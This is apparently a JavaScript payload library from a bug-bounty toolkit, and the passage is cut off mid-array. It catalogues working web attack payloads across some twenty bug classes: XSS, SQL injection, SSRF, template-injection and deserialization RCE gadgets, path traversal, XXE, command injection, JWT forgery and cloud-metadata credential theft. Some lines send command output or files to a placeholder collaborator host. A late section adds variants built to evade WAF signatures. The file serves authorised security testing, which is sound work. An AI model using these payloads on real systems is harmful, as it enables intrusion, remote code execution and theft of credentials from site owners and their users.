'use strict';

/**
 * NEXUS-BOUNTY :: hunt library
 * ---------------------------------------------------------------------------
 * Two things live here, both data-only:
 *
 *   1. payload forge  - a curated, context-tagged reference of detection
 *                       payloads for the bug classes a hunter actually meets,
 *                       plus a deterministic synthesiser that derives encoded
 *                       variants (URL, HTML entity, unicode, case/comment split)
 *                       so a WAF test matrix does not have to be typed by hand.
 *   2. rule packs     - scan presets that map a hunting intent (takeover,
 *                       secrets, misconfig, cve sweep, api, js analysis) onto
 *                       the orchestrator's knobs, together with the manual
 *                       checklist that no scanner can do for you.
 *
 * Nothing in this module sends traffic. It returns strings; a human decides
 * whether they belong in a request, and the scope firewall still gates every
 * scan that the orchestrator itself runs.
 */

/* ========================================================================== *
 * Payload families
 * ========================================================================== */

const FAMILIES = [
  {
    id: 'xss',
    label: 'Cross-site scripting',
    short: 'XSS',
    cwe: 'CWE-79',
    severity: 'High',
    where: 'reflected params, stored fields, DOM sinks, markdown renderers, file names in listings',
    confirm: 'the value must execute, not just reflect — check the sink (innerHTML, eval, attribute context) before reporting',
    contexts: ['html', 'attr', 'js', 'url', 'polyglot'],
  },
  {
    id: 'sqli',
    label: 'SQL injection',
    short: 'SQLi',
    cwe: 'CWE-89',
    severity: 'Critical',
    where: 'numeric/string params, ORDER BY, LIMIT, search filters, JSON bodies, cookies used in queries',
    confirm: 'differential response on a boolean pair beats a single error string — always compare 1=1 against 1=2',
    contexts: ['error', 'boolean', 'time', 'union', 'stacked'],
  },
  {
    id: 'ssrf',
    label: 'Server-side request forgery',
    short: 'SSRF',
    cwe: 'CWE-918',
    severity: 'High',
    where: 'image/url importers, webhooks, PDF renderers, previews, oEmbed, avatar fetch, XML parsers',
    confirm: 'a callback to your own listener, or a distinguishable local response — a 200 with empty body proves nothing',
    contexts: ['internal', 'metadata', 'bypass', 'scheme'],
  },
  {
    id: 'ssti',
    label: 'Server-side template injection',
    short: 'SSTI',
    cwe: 'CWE-1336',
    severity: 'Critical',
    where: 'name/email templates, invoice headers, 404 pages, email previews, report exports',
    confirm: '7*7 must come back as 49 in the rendered output, not in the JSON echo of the template',
    contexts: ['generic', 'jinja', 'twig', 'freemarker', 'erb'],
  },
  {
    id: 'lfi',
    label: 'Path traversal / LFI',
    short: 'LFI',
    cwe: 'CWE-22',
    severity: 'High',
    where: 'file= params, template loaders, language switches, log viewers, download endpoints, zip extractors',
    confirm: 'read a file you cannot otherwise see; a generic error is not a finding',
    contexts: ['unix', 'windows', 'encoded', 'wrapper'],
  },
  {
    id: 'open_redirect',
    label: 'Open redirect',
    short: 'Redirect',
    cwe: 'CWE-601',
    severity: 'Med',
    where: 'next/return/redirect/continue params, OAuth callbacks, logout, language switchers, SSO',
    confirm: 'the 30x Location must point off-site; a meta-refresh counts if it leaves the origin',
    contexts: ['absolute', 'scheme_relative', 'bypass'],
  },
  {
    id: 'xxe',
    label: 'XML external entity',
    short: 'XXE',
    cwe: 'CWE-611',
    severity: 'High',
    where: 'SOAP endpoints, SAML, DOCX/XLSX/SVG uploads, RSS importers, XML APIs',
    confirm: 'file content in the response (in-band) or an OAST callback (blind) — do not stop at a parser error',
    contexts: ['inband', 'oob', 'parameter_entity', 'svg'],
  },
  {
    id: 'cmdi',
    label: 'OS command injection',
    short: 'CMDi',
    cwe: 'CWE-78',
    severity: 'Critical',
    where: 'ping/traceroute tools, image converters, PDF/ffmpeg pipelines, backup names, cron fields',
    confirm: 'time-based or OAST, never a crash; `sleep 5` twice to rule out a slow endpoint',
    contexts: ['unix', 'windows', 'blind'],
  },
  {
    id: 'crlf',
    label: 'CRLF / header injection',
    short: 'CRLF',
    cwe: 'CWE-113',
    severity: 'Med',
    where: 'redirect targets, filename in Content-Disposition, host/path reflected into headers, mail headers',
    confirm: 'a second header or a split response body, not just a 400',
    contexts: ['header', 'cookie', 'log'],
  },
  {
    id: 'nosqli',
    label: 'NoSQL injection',
    short: 'NoSQLi',
    cwe: 'CWE-943',
    severity: 'High',
    where: 'login bodies that accept JSON, $where filters, Mongo-backed search, GraphQL resolvers',
    confirm: 'auth bypass with $ne on the password field, or a regex-based oracle',
    contexts: ['mongo', 'operator', 'js'],
  },
  {
    id: 'jwt',
    label: 'JWT weaknesses',
    short: 'JWT',
    cwe: 'CWE-347',
    severity: 'High',
    where: 'Authorization headers, session cookies, SSO tokens, password-reset tokens',
    confirm: 'a forged token that the server accepts on a protected route — decode, do not guess',
    contexts: ['alg_none', 'kid', 'jku', 'weak_secret'],
  },
  {
    id: 'graphql',
    label: 'GraphQL surface',
    short: 'GraphQL',
    cwe: 'CWE-200',
    severity: 'Med',
    where: '/graphql, /api/graphql, /v1/graphql, introspection left on in production',
    confirm: 'introspection or field suggestions that expose schema the UI never shows',
    contexts: ['introspection', 'suggestions', 'batching'],
  },
  {
    id: 'proto',
    label: 'Prototype pollution',
    short: 'Proto',
    cwe: 'CWE-1321',
    severity: 'High',
    where: 'JSON merge endpoints, query-string parsers, config importers, client-side deep-merge in JS bundles',
    confirm: 'a polluted property observable in a later response or in the DOM',
    contexts: ['query', 'json', 'client'],
  },
  {
    id: 'cloud_meta',
    label: 'Cloud metadata',
    short: 'IMDS',
    cwe: 'CWE-918',
    severity: 'Critical',
    where: 'anything that fetches a URL server-side — pair with SSRF',
    confirm: 'role credentials or instance identity document, redacted before it reaches a report',
    contexts: ['aws', 'gcp', 'azure', 'other'],
  },
  {
    id: 'bypass_403',
    label: 'Access-control bypass',
    short: '403',
    cwe: 'CWE-284',
    severity: 'High',
    where: 'admin panels, /internal, API versions, static-looking paths behind a reverse proxy',
    confirm: 'the same protected content, not a custom 200 error page',
    contexts: ['header', 'path', 'encoding'],
  },
  {
    id: 'cors',
    label: 'CORS misconfiguration',
    short: 'CORS',
    cwe: 'CWE-942',
    severity: 'Med',
    where: 'API hosts, /api/*, authenticated JSON endpoints',
    confirm: 'ACAO reflects your origin AND ACAC is true on a credentialed request',
    contexts: ['origin', 'null', 'prefix'],
  },
  {
    id: 'host_header',
    label: 'Host header injection',
    short: 'Host',
    cwe: 'CWE-644',
    severity: 'Med',
    where: 'password reset links, absolute URL generation, cache poisoning, vhost routing',
    confirm: 'the poisoned host appears in a link the victim clicks, or in a cached response',
    contexts: ['host', 'forwarded', 'absolute'],
  },
  {
    id: 'deser',
    label: 'Insecure deserialization',
    short: 'Deser',
    cwe: 'CWE-502',
    severity: 'Critical',
    where: 'session cookies, viewstate, JSON APIs with type information (Fastjson/Jackson), PHP unserialize, pickled cache values, message queues, RMI/LDAP lookups',
    confirm: 'a gadget that executes, not a class-not-found error - a 500 with a stack trace naming a deserializer means the sink is reachable and the chain is the only work left',
    contexts: ['java', 'php', 'python', 'node', 'dotnet', 'ruby', 'yaml'],
  },
  {
    id: 'jndi',
    label: 'JNDI / Log4Shell lookup',
    short: 'JNDI',
    cwe: 'CWE-917',
    severity: 'Critical',
    where: 'anything a JVM logs - User-Agent, X-Forwarded-For, username fields, search boxes, chat nicknames, error messages that echo input',
    confirm: 'a DNS or LDAP callback to your listener carrying the hostname; the JNDI string is only the request, the callback is the finding',
    contexts: ['ldap', 'rmi'],
  },
];

/* ========================================================================== *
 * Payload seeds
 * ========================================================================== */

const P = (family, context, payload, note, tags = []) => ({ family, context, payload, note, tags });

const PAYLOADS = [
  /* ------------------------------------------------------------------ xss */
  P('xss', 'html', '<script>alert(1)</script>', 'baseline — if this is blocked, everything else is a bypass exercise', ['baseline']),
  P('xss', 'html', '<img src=x onerror=alert(1)>', 'no script tag, fires on load failure'),
  P('xss', 'html', '<svg onload=alert(1)>', 'SVG handler, survives many HTML sanitisers'),
  P('xss', 'html', '<svg><animate onbegin=alert(1) attributeName=x dur=1s>', 'animation event, no user interaction'),
  P('xss', 'html', '<details open ontoggle=alert(1)>', 'toggle fires when the element is inserted'),
  P('xss', 'html', '<body onpageshow=alert(1)>', 'fires on bfcache restore too'),
  P('xss', 'html', '<iframe srcdoc="<script>alert(1)</script>">', 'nested document context'),
  P('xss', 'html', '<math><mtext><table><mglyph><style><!--</style><img title="--><img src=1 onerror=alert(1)>">', 'mutation-XSS chain for DOMPurify-style sanitisers', ['bypass', 'mutation']),
  P('xss', 'html', '<noscript><p title="</noscript><img src=x onerror=alert(1)>">', 'parser-differential bypass'),
  P('xss', 'html', '<template><script>alert(1)</script></template>', 'inert template content that some sanitisers re-parse'),
  P('xss', 'attr', '" autofocus onfocus=alert(1) x="', 'breaks out of a quoted attribute'),
  P('xss', 'attr', "' autofocus onfocus=alert(1) x='", 'single-quoted variant'),
  P('xss', 'attr', '"><img src=x onerror=alert(1)>', 'closes the attribute and the tag'),
  P('xss', 'attr', '" onmouseover="alert(1)', 'event handler without a new tag'),
  P('xss', 'attr', 'javascript:alert(1)', 'href/src context'),
  P('xss', 'attr', 'data:text/html,<script>alert(1)</script>', 'href context where javascript: is filtered'),
  P('xss', 'js', "';alert(1);//", 'single-quoted JS string breakout'),
  P('xss', 'js', "\\';alert(1);//", 'already-escaped string'),
  P('xss', 'js', '</script><script>alert(1)</script>', 'inline script block breakout'),
  P('xss', 'js', '${alert(1)}', 'template literal context'),
  P('xss', 'js', '\\u003cimg src=x onerror=alert(1)\\u003e', 'unicode escapes for JSON-embedded HTML'),
  P('xss', 'url', 'javascript:alert(1)', 'location/href assignment'),
  P('xss', 'url', 'jav%09ascript:alert(1)', 'tab inside the scheme'),
  P('xss', 'polyglot', 'jaVasCript:/*-/*`/*\\`/*\'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e', 'classic polyglot — one string for html/attr/js contexts', ['polyglot']),
  P('xss', 'polyglot', '"><svg/onload=alert(1)>', 'shortest attribute+tag breakout'),

  /* ----------------------------------------------------------------- sqli */
  P('sqli', 'error', "'", 'single quote — watch for 500s and driver fingerprints', ['baseline']),
  P('sqli', 'error', '"', 'double quote, common in numeric contexts cast to text'),
  P('sqli', 'error', "')", 'closes a function call such as lower(...)'),
  P('sqli', 'error', "';", 'statement terminator probe'),
  P('sqli', 'boolean', "' OR '1'='1", 'true pair — must differ from the false pair'),
  P('sqli', 'boolean', "' AND '1'='2", 'false pair, compare against the true pair'),
  P('sqli', 'boolean', "1 OR 1=1", 'numeric context'),
  P('sqli', 'boolean', "1 AND 1=2", 'numeric false pair'),
  P('sqli', 'boolean', "admin'-- -", 'auth bypass classic'),
  P('sqli', 'boolean', "' OR 1=1 LIMIT 1-- -", 'login forms that fetch one row'),
  P('sqli', 'time', "' OR SLEEP(5)-- -", 'MySQL/MariaDB'),
  P('sqli', 'time', "'||pg_sleep(5)-- -", 'PostgreSQL'),
  P('sqli', 'time', "'; WAITFOR DELAY '0:0:5'-- -", 'MSSQL'),
  P('sqli', 'time', "' AND 1=(SELECT 1 FROM PG_SLEEP(5))-- -", 'PostgreSQL, expression form'),
  P('sqli', 'union', "' UNION SELECT NULL-- -", 'column count oracle — widen until the error stops'),
  P('sqli', 'union', "' UNION SELECT NULL,NULL,NULL-- -", 'three columns'),
  P('sqli', 'union', "' UNION ALL SELECT version(),user(),database()-- -", 'data extraction once the count matches'),
  P('sqli', 'stacked', "'; SELECT 1-- -", 'stacked queries, usually not reachable through a driver'),

  /* ----------------------------------------------------------------- ssrf */
  P('ssrf', 'internal', 'http://127.0.0.1/', 'loopback baseline'),
  P('ssrf', 'internal', 'http://localhost/', 'name form of loopback'),
  P('ssrf', 'internal', 'http://[::1]/', 'IPv6 loopback'),
  P('ssrf', 'internal', 'http://127.0.0.1:8080/actuator/health', 'common internal admin port'),
  P('ssrf', 'internal', 'http://127.0.0.1:6379/', 'redis probe — a fast reply means something is listening'),
  P('ssrf', 'bypass', 'http://127.1/', 'shortened loopback'),
  P('ssrf', 'bypass', 'http://0177.0.0.1/', 'octal IP'),
  P('ssrf', 'bypass', 'http://2130706433/', 'decimal IP'),
  P('ssrf', 'bypass', 'http://0x7f000001/', 'hex IP'),
  P('ssrf', 'bypass', 'http://[::ffff:127.0.0.1]/', 'IPv4-mapped IPv6'),
  P('ssrf', 'bypass', 'http://127.0.0.1.nip.io/', 'DNS name that resolves to loopback'),
  P('ssrf', 'bypass', 'http://evil.example@127.0.0.1/', 'userinfo confusion'),
  P('ssrf', 'bypass', 'http://127.0.0.1#@evil.example/', 'fragment confusion'),
  P('ssrf', 'metadata', 'http://169.254.169.254/latest/meta-data/', 'AWS IMDSv1'),
  P('ssrf', 'metadata', 'http://169.254.169.254/latest/api/token', 'AWS IMDSv2 token endpoint (PUT)'),
  P('ssrf', 'metadata', 'http://metadata.google.internal/computeMetadata/v1/?recursive=true', 'GCP — needs Metadata-Flavor: Google'),
  P('ssrf', 'metadata', 'http://169.254.169.254/metadata/instance?api-version=2021-02-01', 'Azure — needs Metadata: true'),
  P('ssrf', 'metadata', 'http://100.100.100.200/latest/meta-data/', 'Alibaba Cloud'),
  P('ssrf', 'scheme', 'file:///etc/passwd', 'file scheme, only when the fetcher allows it'),
  P('ssrf', 'scheme', 'gopher://127.0.0.1:6379/_INFO', 'gopher — request smuggling into a text protocol'),
  P('ssrf', 'scheme', 'dict://127.0.0.1:11211/stat', 'memcached via dict'),

  /* ----------------------------------------------------------------- ssti */
  P('ssti', 'generic', '{{7*7}}', 'Jinja2/Twig/Nunjucks family probe'),
  P('ssti', 'generic', '${7*7}', 'Java EL, Spring, Freemarker alternative'),
  P('ssti', 'generic', '#{7*7}', 'Ruby, Thymeleaf'),
  P('ssti', 'generic', '<%= 7*7 %>', 'ERB, EJS'),
  P('ssti', 'generic', '{7*7}', 'Smarty'),
  P('ssti', 'generic', '{{7*\'7\'}}', '49 vs 7777777 tells Jinja2 from Twig'),
  P('ssti', 'generic', '${7*7}${7*7}', 'concatenated probe to spot partial evaluation'),
  P('ssti', 'jinja', "{{config.items()}}", 'Flask config leak'),
  P('ssti', 'jinja', "{{''.__class__.__mro__[1].__subclasses__()}}", 'class walk — look for subprocess.Popen'),
  P('ssti', 'jinja', "{{cycler.__init__.__globals__.os.popen('id').read()}}", 'RCE via cycler when the class walk is blocked'),
  P('ssti', 'twig', "{{_self.env.registerUndefinedFilterCallback('exec')}}", 'Twig < 1.38 gadget chain'),
  P('ssti', 'freemarker', '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}', 'Freemarker RCE'),
  P('ssti', 'erb', '<%= system("id") %>', 'ERB direct call'),

  /* ------------------------------------------------------------------ lfi */
  P('lfi', 'unix', '../../../../../../etc/passwd', 'baseline traversal'),
  P('lfi', 'unix', '../../../../../../etc/hostname', 'short file, sometimes less filtered'),
  P('lfi', 'unix', '....//....//....//etc/passwd', 'filter strips ../ once'),
  P('lfi', 'unix', '..%2f..%2f..%2f..%2fetc%2fpasswd', 'encoded slashes'),
  P('lfi', 'unix', '%252e%252e%252f%252e%252e%252fetc%252fpasswd', 'double encoding'),
  P('lfi', 'unix', '/etc/passwd%00.png', 'null byte on old PHP'),
  P('lfi', 'unix', '../../../../../../proc/self/environ', 'env vars, often holds secrets'),
  P('lfi', 'unix', '../../../../../../var/log/auth.log', 'log poisoning target'),
  P('lfi', 'windows', '..\\..\\..\\..\\windows\\win.ini', 'windows baseline'),
  P('lfi', 'windows', '..%5c..%5c..%5cwindows%5cwin.ini', 'encoded backslash'),
  P('lfi', 'windows', 'C:\\Windows\\System32\\drivers\\etc\\hosts', 'absolute path'),
  P('lfi', 'encoded', '..%c0%af..%c0%af..%c0%afetc/passwd', 'overlong UTF-8, legacy IIS'),
  P('lfi', 'wrapper', 'php://filter/convert.base64-encode/resource=index.php', 'source disclosure without execution'),
  P('lfi', 'wrapper', 'php://filter/read=string.rot13/resource=index.php', 'filter chain alternative'),
  P('lfi', 'wrapper', 'data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+', 'code execution when wrappers are enabled'),
  P('lfi', 'wrapper', 'expect://id', 'expect wrapper, rarely enabled'),

  /* -------------------------------------------------------- open redirect */
  P('open_redirect', 'absolute', 'https://evil.example/', 'baseline off-site target'),
  P('open_redirect', 'absolute', 'https://evil.example/%2f..', 'path that ends up back on target'),
  P('open_redirect', 'scheme_relative', '//evil.example/', 'protocol-relative'),
  P('open_redirect', 'scheme_relative', '/\\evil.example/', 'browser treats backslash as slash'),
  P('open_redirect', 'bypass', 'https:evil.example', 'colon without slashes'),
  P('open_redirect', 'bypass', 'https://target.example@evil.example/', 'userinfo trick'),
  P('open_redirect', 'bypass', '////evil.example/', 'slash padding'),
  P('open_redirect', 'bypass', 'https://evil.example%23.target.example/', 'fragment confusion'),
  P('open_redirect', 'bypass', 'java\nscript:alert(1)', 'redirect that becomes XSS in some clients'),

  /* ------------------------------------------------------------------ xxe */
  P('xxe', 'inband', '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>', 'classic in-band file read'),
  P('xxe', 'inband', '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><foo>&xxe;</foo>', 'windows variant'),
  P('xxe', 'oob', '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://COLLABORATOR/x.dtd"> %xxe;]><foo/>', 'blind — needs an OAST listener'),
  P('xxe', 'parameter_entity', '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd"><!ENTITY % dtd "<!ENTITY &#x25; send SYSTEM \'http://COLLABORATOR/?x=%file;\'>"> %dtd; %send;]><foo/>', 'blind exfil through a parameter entity'),
  P('xxe', 'svg', '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><image xlink:href="file:///etc/passwd"/></svg>', 'SVG upload path'),
  P('xxe', 'svg', '<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>', 'entity inside SVG text'),

  /* ----------------------------------------------------------------- cmdi */
  P('cmdi', 'unix', ';id', 'statement separator'),
  P('cmdi', 'unix', '|id', 'pipe'),
  P('cmdi', 'unix', '||id', 'or-short-circuit'),
  P('cmdi', 'unix', '&&id', 'and-short-circuit'),
  P('cmdi', 'unix', '`id`', 'backticks'),
  P('cmdi', 'unix', '$(id)', 'subshell'),
  P('cmdi', 'unix', '%0aid', 'newline separator'),
  P('cmdi', 'unix', ';sleep 5;', 'time oracle'),
  P('cmdi', 'windows', '& whoami', 'cmd separator'),
  P('cmdi', 'windows', '| whoami', 'pipe'),
  P('cmdi', 'windows', '%0a whoami', 'newline'),
  P('cmdi', 'blind', ';curl http://COLLABORATOR/$(whoami)', 'OAST with data in the path'),
  P('cmdi', 'blind', ';nslookup $(whoami).COLLABORATOR', 'DNS-only exfil through egress', ['blind']),

  /* ----------------------------------------------------------------- crlf */
  P('crlf', 'header', '%0d%0aX-Injected: nexus', 'header split'),
  P('crlf', 'header', '%0d%0aSet-Cookie: nexus=1; Path=/', 'cookie injection'),
  P('crlf', 'header', '%0aX-Injected: nexus', 'LF only, some stacks accept it'),
  P('crlf', 'cookie', '%0d%0a%0d%0a<script>alert(1)</script>', 'response body split'),
  P('crlf', 'log', 'test%0d%0a2024-01-01 INFO forged line', 'log injection, useful for poisoning a viewer'),

  /* --------------------------------------------------------------- nosqli */
  P('nosqli', 'operator', '{"username":{"$ne":null},"password":{"$ne":null}}', 'login bypass with operators'),
  P('nosqli', 'operator', '{"username":"admin","password":{"$gt":""}}', 'password greater-than trick'),
  P('nosqli', 'operator', '{"$where":"this.password.match(/^a/)"}', '$where oracle'),
  P('nosqli', 'operator', 'username[$ne]=x&password[$ne]=x', 'PHP array syntax reaching a Mongo driver'),
  P('nosqli', 'js', "' || '1'=='1", 'string concatenation in a JS-backed query'),
  P('nosqli', 'js', "'; return true; var x='", 'injection into a $where function body'),

  /* ------------------------------------------------------------------- jwt */
  P('jwt', 'alg_none', 'eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9.', 'header {"alg":"none"} — strip the signature'),
  P('jwt', 'alg_none', 'eyJhbGciOiJOb25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiJ9.', 'capitalised None bypasses naive checks'),
  P('jwt', 'kid', '{"alg":"HS256","kid":"../../../../../../dev/null"}', 'kid path traversal → empty HMAC key'),
  P('jwt', 'kid', '{"alg":"HS256","kid":"file:///dev/null"}', 'kid as a file URI'),
  P('jwt', 'jku', '{"alg":"HS256","jku":"https://evil.example/jwks.json"}', 'point the verifier at your own key set'),
  P('jwt', 'weak_secret', 'hashcat -m 16500 token.jwt rockyou.txt', 'crack HS256 offline before assuming it is strong'),

  /* --------------------------------------------------------------- graphql */
  P('graphql', 'introspection', '{"query":"{__schema{types{name fields{name type{name}}}}}"}', 'full schema dump'),
  P('graphql', 'introspection', '{"query":"query{__typename}"}', 'cheapest liveness check'),
  P('graphql', 'suggestions', '{"query":"{ userr { id } }"}', 'typo probe — "did you mean" leaks field names'),
  P('graphql', 'batching', '[{"query":"{__typename}"},{"query":"{__typename}"}]', 'array batching for rate-limit bypass'),
  P('graphql', 'batching', '{"query":"query{ a: __typename b: __typename }"}', 'alias-based batching in one operation'),

  /* ------------------------------------------------------------ prototype */
  P('proto', 'query', '__proto__[polluted]=nexus', 'query-string parser'),
  P('proto', 'query', 'constructor[prototype][polluted]=nexus', 'constructor path'),
  P('proto', 'json', '{"__proto__":{"polluted":true}}', 'JSON body merge'),
  P('proto', 'json', '{"constructor":{"prototype":{"polluted":true}}}', 'constructor form'),
  P('proto', 'client', '?__proto__.innerHTML=<img src=x onerror=alert(1)>', 'DOM pollution through a jQuery-style deep extend'),

  /* ----------------------------------------------------------- cloud meta */
  P('cloud_meta', 'aws', 'curl -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/', 'IMDSv2 role list'),
  P('cloud_meta', 'aws', 'http://169.254.169.254/latest/user-data', 'user-data often holds bootstrap secrets'),
  P('cloud_meta', 'gcp', 'curl -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token', 'GCP access token'),
  P('cloud_meta', 'azure', 'curl -H "Metadata: true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"', 'Azure managed identity token'),
  P('cloud_meta', 'other', 'http://100.100.100.200/latest/meta-data/ram/security-credentials/', 'Alibaba RAM role'),
  P('cloud_meta', 'other', 'http://169.254.170.2/v2/credentials', 'ECS task role endpoint'),

  /* ----------------------------------------------------------- bypass 403 */
  P('bypass_403', 'header', 'X-Forwarded-For: 127.0.0.1', 'trusted-proxy bypass'),
  P('bypass_403', 'header', 'X-Original-URL: /admin', 'path override at the reverse proxy'),
  P('bypass_403', 'header', 'X-Rewrite-URL: /admin', 'nginx/IIS rewrite'),
  P('bypass_403', 'header', 'X-Custom-IP-Authorization: 127.0.0.1', 'common AWS ALB rule bypass'),
  P('bypass_403', 'path', '/admin/..;/', 'Tomcat path normalisation'),
  P('bypass_403', 'path', '/%2e/admin/', 'encoded dot segment'),
  P('bypass_403', 'path', '//admin//', 'duplicate slashes'),
  P('bypass_403', 'path', '/admin%20', 'trailing space'),
  P('bypass_403', 'path', '/admin.json', 'content-negotiation bypass'),
  P('bypass_403', 'encoding', '/%61dmin', 'single-character encoding'),

  /* ---------------------------------------------------------------- cors */
  P('cors', 'origin', 'Origin: https://evil.example', 'reflection baseline'),
  P('cors', 'null', 'Origin: null', 'sandboxed iframe / data: URI origin'),
  P('cors', 'prefix', 'Origin: https://target.example.evil.example', 'suffix-match bug'),
  P('cors', 'prefix', 'Origin: https://evil-target.example', 'prefix-match bug'),
  P('cors', 'origin', 'Origin: https://target.example', 'control: the real origin must also be allowed'),

  /* ----------------------------------------------------------- host header */
  P('host_header', 'host', 'Host: evil.example', 'absolute URL generation'),
  P('host_header', 'forwarded', 'X-Forwarded-Host: evil.example', 'proxy trust'),
  P('host_header', 'forwarded', 'X-Forwarded-Host: evil.example:443', 'with a port, defeats host validation'),
  P('host_header', 'absolute', 'GET https://evil.example/ HTTP/1.1', 'absolute-form request line'),

  /* ==================================================================== *
   * 2026-11 refresh                                                      *
   *                                                                      *
   * Added because these are what actually gets found now, and because    *
   * the older entries in this file are all the shapes WAF vendors long   *
   * ago wrote signatures for. Every row below is a shape that still      *
   * reaches origins in 2026: parser differentials, encoding the origin   *
   * accepts and the filter does not, and gadget syntax rather than       *
   * command syntax.                                                       *
   * ==================================================================== */

  /* ------------------------------------------------ sqli: signature evasion */
  P('sqli', 'time', "' AND (SELECT 1 FROM (SELECT SLEEP(5))a)-- -", 'derived table hides the time function from keyword matchers', ['bypass']),
  P('sqli', 'time', "'||(SELECT 1 FROM pg_sleep(5))||'", 'PostgreSQL concat form, no AND keyword', ['bypass']),
  P('sqli', 'time', "';SELECT pg_sleep(5)-- -", 'stacked on drivers that allow it'),
  P('sqli', 'time', "' AND 1=(SELECT 1 FROM GENERATE_SERIES(1,50000000))-- -", 'CPU burn instead of sleep, no sleep() signature', ['bypass']),
  P('sqli', 'boolean', "' AND SUBSTRING(@@version,1,1)='8'-- -", 'MySQL version oracle, no comparison against a literal', ['bypass']),
  P('sqli', 'error', "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))", 'error-based exfil through EXTRACTVALUE', ['bypass']),
  P('sqli', 'error', "' AND UPDATEXML(1,CONCAT(0x7e,(SELECT user())),1)-- -", 'error-based, MySQL 5.1+'),
  P('sqli', 'union', "' UNION SELECT NULL,NULL-- -", 'two-column probe before widening'),
  P('sqli', 'union', "'/*!50000UNION*//*!50000SELECT*/NULL-- -", 'versioned comment splits the UNION keyword', ['bypass']),
  P('sqli', 'union', "' UNION%0ASELECT NULL-- -", 'newline inside the statement defeats single-line regex', ['bypass']),
  P('sqli', 'stacked', "';EXEC xp_cmdshell 'whoami'-- -", 'MSSQL command execution, needs xp_cmdshell enabled'),
  P('sqli', 'stacked', "';COPY (SELECT '') TO PROGRAM 'id'-- -", 'PostgreSQL COPY TO PROGRAM, 9.3+ remote execution'),

  /* -------------------------------------------------- cmd injection: no shell */
  P('cmdi', 'unix', ';echo${IFS}id', 'brace expansion substitutes for the space a filter strips', ['bypass']),
  P('cmdi', 'unix', ';cat${IFS}/etc/passwd', 'same trick, file read'),
  P('cmdi', 'unix', '$IFS`id`', 'IFS in place of whitespace'),
  P('cmdi', 'unix', ';{id,}', 'brace expansion executes without any separator character'),
  P('cmdi', 'unix', ';id>\'/tmp/x\'', 'redirect to prove execution when output is not returned'),
  P('cmdi', 'unix', ';/???/??d', 'glob expansion hides the binary name from a blocklist', ['bypass']),
  P('cmdi', 'unix', ';$(printf \\x69\\x64)', 'hex-escaped command name', ['bypass']),
  P('cmdi', 'unix', ';python3 -c \'import os;os.system("id")\'', 'interpreter indirection when direct separators are filtered'),
  P('cmdi', 'windows', '& powershell -c "whoami"', 'powershell indirection'),
  P('cmdi', 'windows', '& certutil -urlcache -f http://COLLABORATOR/x x', 'egress test with a signed Microsoft binary', ['bypass']),
  P('cmdi', 'windows', '| set /p="" < C:\\Windows\\win.ini & whoami', 'redirection-based execution'),
  P('cmdi', 'blind', ';curl -s http://COLLABORATOR/$(id|base64 -w0)', 'OAST with base64 so special characters survive'),
  P('cmdi', 'blind', ';timeout 5 sleep 5', 'time oracle that survives a sleep blocklist', ['bypass']),

  /* ------------------------------------------- deserialization signatures */
  P('deser', 'java', 'rO0ABXNyABdqYXZhLnV0aWwuUHJpb3JpdHlRdWV1ZQ==', 'base64 java serialization magic (AC ED 00 05) - ysoserial shape', ['gadget']),
  P('deser', 'java', 'aced0005737200116a6176612e7574696c2e486173684d6170', 'raw hex stream header, for a binary body'),
  P('deser', 'java', '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://COLLABORATOR/x","autoCommit":true}', 'Fastjson JNDI, the RCE shape behind several 2024-2026 CVEs', ['gadget']),
  P('deser', 'java', '{"@class":"java.lang.Runtime","@type":"com.sun.rowset.JdbcRowSetImpl"}', 'Jackson default-typing allowlist bypass shape', ['gadget']),
  P('deser', 'php', 'O:8:"stdClass":1:{s:1:"a";s:2:"id";}', 'PHP object injection baseline'),
  P('deser', 'php', 'a:2:{i:0;s:4:"test";i:1;O:8:"stdClass":0:{}}', 'array wrapper hides the object from a naive scan'),
  P('deser', 'python', "cos\nsystem\n(S'id'\ntR.", 'pickle reduce payload, yaml/python object walk', ['gadget']),
  P('deser', 'python', 'gASVHwAAAAAAAABdlI0AAABjb3NzeXN0ZW0KU3N5c3RlbQp0Ui4=', 'base64 pickle, for a body that expects b64'),
  P('deser', 'node', '{"rce":"_$$ND_FUNC$$_function(){require(\'child_process\').exec(\'id\')}()"}', 'node-serialize IIFE gadget', ['gadget']),
  P('deser', 'dotnet', 'AAEAAAD/////AQAAAAAAAAAMAgAAAFRTeXN0ZW0=', 'BinaryFormatter stream header, ysoserial.net shape', ['gadget']),
  P('deser', 'ruby', 'BAhbB0kiEWBpZAY6BkVU--', 'Marshal.dump payload, base64 wrapped', ['gadget']),
  P('deser', 'yaml', '!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://COLLABORATOR/"]]]]', 'SnakeYAML arbitrary class load', ['gadget']),

  /* ----------------------------------------------------- SSTI: modern engines */
  P('ssti', 'jinja', "{{lipsum.__globals__['os'].popen('id').read()}}", 'class walk through lipsum, bypasses __subclasses__ blocks', ['bypass']),
